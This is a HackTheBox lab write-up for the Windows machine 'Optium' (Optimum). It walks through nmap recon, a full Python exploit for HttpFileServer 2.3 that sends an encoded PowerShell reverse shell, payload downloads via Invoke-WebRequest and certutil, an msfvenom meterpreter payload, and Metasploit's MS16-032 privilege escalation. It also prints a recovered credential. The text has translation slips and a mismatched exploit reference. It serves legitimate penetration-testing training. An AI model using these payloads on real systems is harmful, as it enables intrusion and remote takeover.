---
description: >-
  Optium HackTheBox Easy Windows machine writeup covering HttpFileServer 2.3 Exploitation
  (RCE), System Enumeration - Windows Exploit Suggester, Windows Server 12 (MS16-032)
  (Privilege Escalation), with practical enumeration, exploitation, foothold, and privilege
  escalation notes.
icon: windows
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - optium
  - httpfileserver-2-3-exploitation-rce
  - system-enumeration-windows-exploit-suggester
  - windows-server-12-ms16-032-privilege-escalation
  - penetration-testing
  - privilege-escalation
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# Optium HackTheBox Writeup

{% embed url="https://app.hackthebox.com/machines/6" %}

{% hint style="warning" %}
**Skills:**

* HttpFileServer 2.3 Exploitation (RCE)
* System Enumeration - Windows Exploit Suggester
* Windows Server 12 (MS16-032) (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2469).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2470).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap --open -p- -sS --min-rate 5000 -vvv -n -Pn 10.10.10.8 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{2A4D02E9-3F5C-40F4-AA42-05F0A0DD3E29}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them into the clipboard (80)

<figure><img src="../../../.gitbook/assets/image (2471).png" alt="" width="563"><figcaption></figcaption></figure>

Port Version Scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80 10.10.10.8 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2472).png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/{E147D6CF-06B9-40E8-8BF6-7B51ADAB6152}.png" alt="" width="563"><figcaption></figcaption></figure>

## **Exploitation**

### **Port 80 : HttpFileServer 2.3**

A web server HttpFileServer 2.3 was discovered. After searching, this version is vulnerable to remote code execution (NCE).

<figure><img src="../../../.gitbook/assets/{731A3DDC-DEAA-4E3E-AA5C-B44C842E17CD}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2473).png" alt="" width="503"><figcaption></figcaption></figure>

### **Exploit research**

Command:

```bash
searchsploit -m windows/remote/49584.py
```

{% embed url="https://www.exploit-db.com/exploits/39161" %}

**Python Script Custom**

<figure><img src="../../../.gitbook/assets/image (2474).png" alt=""><figcaption></figcaption></figure>

**Python Script Custom**

The script must be modified to include the following parameters:

* `LHOST` : votre IP locale (VPN).
* `LPORT`: local listening port (ex. 4444).
* `RHOST`: target IP.
* `RPORT`: port of vulnerable service (e.g. 80).

```python
import base64
import os
import urllib.request
import urllib.parse

lhost = "10.10.14.12"
lport = 4444
rhost = "10.10.10.8"
rport = 80

# Define the command to be written to a file
command = f'$client = New-Object System.Net.Sockets.TCPClient("{lhost}",{lport}); $stream = $client.GetStream(); [byte[]]$bytes = 0..65535|%{{0}}; while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){{; $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i); $sendback = (Invoke-Expression $data 2>&1 | Out-String ); $sendback2 = $sendback + "PS " + (Get-Location).Path + "> "; $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2); $stream.Write($sendbyte,0,$sendbyte.Length); $stream.Flush()}}; $client.Close()'

# Encode the command in base64 format
encoded_command = base64.b64encode(command.encode("utf-16le")).decode()
print("/nEncoded the command in base64 format...")

# Define the payload to be included in the URL
payload = f'exec|powershell.exe -ExecutionPolicy Bypass -NoLogo -NonInteractive -NoProfile -WindowStyle Hidden -EncodedCommand {encoded_command}'

# Encode the payload and send a HTTP GET request
encoded_payload = urllib.parse.quote_plus(payload)
url = f'http://{rhost}:{rport}/?search=%00{{.{encoded_payload}.}}'
urllib.request.urlopen(url)
print("/nEncoded the payload and sent a HTTP GET request to the target...")

# Print some information
print("/nPrinting some information for debugging...")
print("lhost: ", lhost)
print("lport: ", lport)
print("rhost: ", rhost)
print("rport: ", rport)
print("payload: ", payload)

# Listen for connections
print("/nListening for connection...")
os.system(f'nc -nlvp {lport}')
```

Listen to your machine:

```bash
rlwrap nc -nlvp 4444
```

<figure><img src="../../../.gitbook/assets/{7D74FA44-9B58-4A85-B29F-DB73C112364F}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{57879AB5-FF32-420A-86D7-FD92EE985043}.png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

### **winPEAS Enumeration** <a href="#winpeas-enumeration" id="winpeas-enumeration"></a>

We launched the winPEAS tool to perform recognition on the target machine via winrm. The aim is to discover sensitive information and identify potential vulnerabilities.

{% embed url="https://github.com/carlospolop/PEASS-ng/releases/tag/20220717" %}

**Download and run winPEAS**

```
Invoke-WebRequest -Uri "http://10.10.14.12/winPEASx64.exe" -OutFile "winPEAS.exe"
./winPEAS.exe
```

<figure><img src="../../../.gitbook/assets/{B96B1BEF-3D88-4DE0-8DF3-1D78B38CB2FD}.png" alt=""><figcaption></figcaption></figure>

This allowed us to discover critical information, such as passwords and details about the version of the operating system.

<figure><img src="../../../.gitbook/assets/{14CF745C-F1A6-42BF-AE0E-A392FC2358A1}.png" alt=""><figcaption></figcaption></figure>

**Discovered Words of Pass**

`kostas:kdeEjDowkS*`

In addition, the tool revealed that the machine was running Windows Server 2012 R2 Standard, a vulnerable version with an associated exploit for climbing privileges via the kernel.

<figure><img src="../../../.gitbook/assets/{658C8C8D-AFCC-4458-A750-A49B85BEF8C8}.png" alt=""><figcaption></figcaption></figure>

### Kernel Exploitation:

We looked for specific Windows Server 2012 R2 exploits for local escalation of privileges. The **MS16-032** exploit proved to be relevant for this version of Windows.

{% embed url="https://github.com/SecWiki/windows-kernel-exploits" %}

* **MS16-032** for Windows 2012 R2 (local privilege escalation).

{% embed url="https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS16-032" %}

### **Reverse Shell via Metasploit**

We then created a.exe file to establish a shell reverse from Metasploit. The following steps were taken:

Listening to Metasploit:

```bash
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.10.14.12
set LPORT 4444
exploit -j
```

Create payload `shell.exe` with the following command:

<pre class="language-bash"><code class="lang-bash"><strong>msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.12 LPORT=4444 -f exe -o shell.exe
</strong></code></pre>

Transfer paymentload using a Python HTTP server and `certutil`:

```bash
python3 -m http.server
```

```powershell
certutil.exe -f -urlcache -split http://10.10.14.12:8000/shell.exe
```

Once the file was transferred, we managed to establish a Meterpreter session (session 1).

<figure><img src="../../../.gitbook/assets/{E5EC4AAC-05B1-49B0-A905-6BE38E958335}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation Vulnerability MS16-032**

After obtaining access to the machine, we looked for the vulnerable exploit in Metasploit:

`exploit/windows/local/ms16_032_secondary_logon_handle_privesc`

<figure><img src="../../../.gitbook/assets/{C17F2E45-D535-442F-8595-F9E1656ECA02}.png" alt="" width="563"><figcaption></figcaption></figure>

We set sessions, set `LHOST` and `LPORT`, and select the Windows x64 target to avoid conflict. After the exploit was completed, we obtained full access to the target system.

<figure><img src="../../../.gitbook/assets/{B41B6ED5-23DE-4E9C-8FB5-914445EE515F}.png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (2475).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{99D019C2-02A3-4AC1-8036-8BE015B4814F}.png" alt="" width="523"><figcaption></figcaption></figure>
